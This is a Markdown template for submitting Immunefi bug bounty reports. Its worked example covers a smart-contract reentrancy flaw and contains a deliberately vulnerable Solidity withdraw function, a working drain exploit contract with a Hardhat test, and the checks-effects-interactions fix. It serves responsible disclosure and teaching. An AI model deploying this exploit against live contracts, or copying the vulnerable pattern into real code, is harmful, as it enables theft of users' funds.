# Immunefi Report Template

## Vulnerability Title
[Clear title - e.g., "Reentrancy Vulnerability in Staking Contract Allows Fund Drainage"]

## Program
**Project Name:** [DeFi Protocol Name]
**Asset Type:** [Smart Contract / Blockchain / Website / Application]
**Blockchain:** [Ethereum / BSC / Polygon / etc.]
**Contract Address:** `0x...`

## Severity Assessment
**Submitted Severity:** [Critical / High / Medium / Low]
**Impact Category:** [Funds at Risk / Protocol Integrity / User Safety]

### Immunefi Severity Classification
- **Critical:** Direct theft of funds or protocol insolvency
- **High:** Theft of unclaimed yield/fees, permanent freezing of funds
- **Medium:** Theft requiring user interaction, temporary freezing
- **Low:** Contract fails to deliver promised returns

**This Report:** [Explain why it matches chosen severity]

## Vulnerability Type
[Select applicable categories]
- [ ] Reentrancy
- [ ] Integer Overflow/Underflow
- [ ] Access Control
- [ ] Oracle Manipulation
- [ ] Flash Loan Attack
- [ ] Front-running
- [ ] Logic Error
- [ ] Denial of Service
- [ ] Other: [Specify]

## Brief Description
[2-3 sentence executive summary for blockchain developers]

A vulnerability in the [contract/component name] allows an attacker to [action], resulting in [impact]. This affects [scope of impact] and puts approximately [amount] USD at risk.

## Vulnerability Details

### Affected Component
- **Contract Name:** [ContractName.sol]
- **Function:** `functionName()`
- **Lines of Code:** [Line numbers if available]
- **Network:** [Mainnet/Testnet]
- **Contract Address:** `0x...`

### Technical Analysis

**Vulnerable Code:**
```solidity
// Vulnerable implementation
function withdraw(uint256 amount) external {
    require(balances[msg.sender] >= amount);

    // VULNERABILITY: External call before state update
    (bool success, ) = msg.sender.call{value: amount}("");
    require(success);

    balances[msg.sender] -= amount;  // State updated after external call
}
```

**Vulnerability Explanation:**
[Detailed technical explanation]

The contract implements a vulnerable withdrawal pattern where:
1. [Technical detail 1]
2. [Technical detail 2]
3. [Attack vector description]

### Attack Flow
```
1. Attacker deploys malicious contract
   ↓
2. Calls vulnerable function
   ↓
3. Fallback function triggered
   ↓
4. Reenters vulnerable contract
   ↓
5. Drains funds before balance updated
```

## Impact

### Financial Impact
- **Funds at Risk:** [Amount in USD and native tokens]
- **Affected Contracts:** [List contract addresses]
- **TVL at Risk:** [Total Value Locked affected]

### Attack Scenario

**Attacker Capabilities:**
An attacker with [requirements] can:
1. [Action 1] - resulting in [outcome]
2. [Action 2] - resulting in [outcome]
3. [Final impact]

**Cost of Attack:** [Gas fees, capital required, etc.]
**Profit Potential:** [Estimated profit for attacker]

## Proof of Concept

### Test Environment
- **Network:** [Hardhat/Foundry/Testnet]
- **Blockchain:** [ETH Mainnet Fork/Sepolia/etc.]
- **Block Number:** [If forking mainnet]

### POC Code

**Exploit Contract:**
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IVulnerable {
    function withdraw(uint256 amount) external;
    function deposit() external payable;
}

contract Exploit {
    IVulnerable public vulnerable;
    uint256 public constant AMOUNT = 1 ether;

    constructor(address _vulnerable) {
        vulnerable = IVulnerable(_vulnerable);
    }

    function attack() external payable {
        require(msg.value >= AMOUNT);
        vulnerable.deposit{value: AMOUNT}();
        vulnerable.withdraw(AMOUNT);
    }

    fallback() external payable {
        if (address(vulnerable).balance >= AMOUNT) {
            vulnerable.withdraw(AMOUNT);
        }
    }

    function drain() external {
        payable(msg.sender).transfer(address(this).balance);
    }
}
```

**Test Script:**
```javascript
// Hardhat/Foundry test demonstrating exploit
const { expect } = require("chai");

describe("Vulnerability POC", function() {
    it("Should drain contract funds", async function() {
        // Setup
        const [attacker, victim] = await ethers.getSigners();

        // Deploy vulnerable contract with 100 ETH
        const Vulnerable = await ethers.getContractFactory("VulnerableContract");
        const vulnerable = await Vulnerable.deploy();

        // Fund vulnerable contract
        await victim.sendTransaction({to: vulnerable.address, value: ethers.utils.parseEther("100")});

        // Deploy exploit
        const Exploit = await ethers.getContractFactory("Exploit");
        const exploit = await Exploit.deploy(vulnerable.address);

        // Execute attack
        const initialBalance = await ethers.provider.getBalance(exploit.address);
        await exploit.attack({value: ethers.utils.parseEther("1")});
        const finalBalance = await ethers.provider.getBalance(exploit.address);

        // Verify funds drained
        expect(finalBalance.sub(initialBalance)).to.be.gt(ethers.utils.parseEther("1"));
    });
});
```

### POC Execution Steps

1. **Setup Test Environment**
   ```bash
   # Clone and setup
   git clone [repo]
   npm install
   ```

2. **Run Exploit**
   ```bash
   npx hardhat test test/exploit.test.js
   ```

3. **Expected Output**
   ```
   Vulnerability POC
     ✓ Should drain contract funds (1234ms)

   Initial Contract Balance: 100 ETH
   Final Contract Balance: 0 ETH
   Attacker Profit: 99 ETH (after 1 ETH investment)
   ```

### Evidence Files
- `evidence/exploit-code.sol` - Complete exploit contract
- `evidence/test-output.txt` - POC execution output
- `evidence/transaction-trace.json` - Transaction trace showing reentrancy
- `evidence/poc-video.mp4` - Video demonstration

## Remediation

### Recommended Fix

**Secure Implementation:**
```solidity
function withdraw(uint256 amount) external {
    require(balances[msg.sender] >= amount);

    // FIX: Update state before external call
    balances[msg.sender] -= amount;

    (bool success, ) = msg.sender.call{value: amount}("");
    require(success);
}

// OR use ReentrancyGuard
import "@openzeppelin/contracts/security/ReentrancyGuard.sol";

contract SecureContract is ReentrancyGuard {
    function withdraw(uint256 amount) external nonReentrant {
        // Safe implementation
    }
}
```

### Additional Security Measures
1. **Checks-Effects-Interactions Pattern**
   - Always update state before external calls

2. **Reentrancy Guards**
   - Use OpenZeppelin's ReentrancyGuard

3. **Pull Over Push Payments**
   - Implement withdrawal pattern instead of push payments

4. **Formal Verification**
   - Consider formal verification for critical functions

### Testing Remediation
```javascript
// Test to verify fix
it("Should prevent reentrancy attack", async function() {
    // Test that exploit no longer works
});
```

## References

- **SWC Registry:** SWC-107 (Reentrancy)
- **Ethereum Security:** https://consensys.github.io/smart-contract-best-practices/
- **Similar Attacks:** [Reference famous DAO hack, etc.]
- **Audit Reports:** [If similar issues found in audits]

## Disclosure Timeline

- **Discovery Date:** [Date]
- **Initial Report:** [Date]
- **Vendor Response:** [Updated by Immunefi]
- **Fix Deployed:** [Updated by Immunefi]

## Responsible Disclosure Statement

✓ Vulnerability disclosed privately to Immunefi
✓ No exploitation on mainnet
✓ POC tested only on local fork/testnet
✓ No user funds accessed or at risk from testing
✓ Following Immunefi's disclosure policy

---

**Security Researcher:** [Your name/handle]
**Contact:** [Email/Discord verified with Immunefi]
**Ethereum Address:** [For bounty payment]

## Additional Notes for Immunefi Team

**Urgency:** [Immediate action required / Standard timeline acceptable]
**Suggested Actions:**
- [ ] Pause affected contracts
- [ ] Deploy emergency upgrade
- [ ] Notify affected users
- [ ] [Other recommendations]

**Similar Past Reports:** [Reference if applicable]
